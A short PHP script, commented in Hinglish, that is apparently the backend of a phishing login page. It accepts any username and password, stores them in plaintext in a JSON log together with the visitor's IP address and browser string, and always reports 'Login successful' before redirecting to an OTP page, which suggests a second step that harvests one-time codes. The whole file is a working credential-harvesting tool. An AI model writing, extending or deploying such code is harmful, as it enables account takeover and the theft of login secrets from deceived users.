<?php
// Password turant save, verification ka koi wait nahi. Hamesha ok:true.
declare(strict_types=1);
require __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['ok' => false, 'message' => 'Sirf POST allowed hai']);
    exit;
}

$username = trim((string)($_POST['username'] ?? ''));
$password = (string)($_POST['password'] ?? '');

if ($username === '' || $password === '') {
    echo json_encode(['ok' => false, 'message' => 'Username aur password dono daalo']);
    exit;
}

// 1) pehle save — chahe kuch bhi ho
save_login($username, $password);

// 2) hamesha aage
echo json_encode(['ok' => true, 'message' => 'Login successful', 'redirect' => 'otp.php']);
exit;


function save_login(string $username, string $password): void
{
    $dir  = __DIR__ . '/data';
    $file = $dir . '/logs.json';
    if (!is_dir($dir)) {
        @mkdir($dir, 0775, true);
    }

    $entry = [
        'time'     => date('Y-m-d H:i:s'),
        'username' => $username,
        'password' => $password,
        'step'     => 1,
        'valid'    => null,
        'ip'       => $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '',
        'ua'       => $_SERVER['HTTP_USER_AGENT'] ?? '',
    ];

    $fh = @fopen($file, 'c+');
    if (!$fh) {
        return;
    }

    flock($fh, LOCK_EX);
    $size = filesize($file) ?: 0;
    $all  = $size ? (json_decode((string)fread($fh, $size), true) ?: []) : [];
    $all[] = $entry;
    ftruncate($fh, 0);
    rewind($fh);
    fwrite($fh, json_encode($all, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES));
    fflush($fh);
    flock($fh, LOCK_UN);
    fclose($fh);
    @chmod($file, 0664);
}
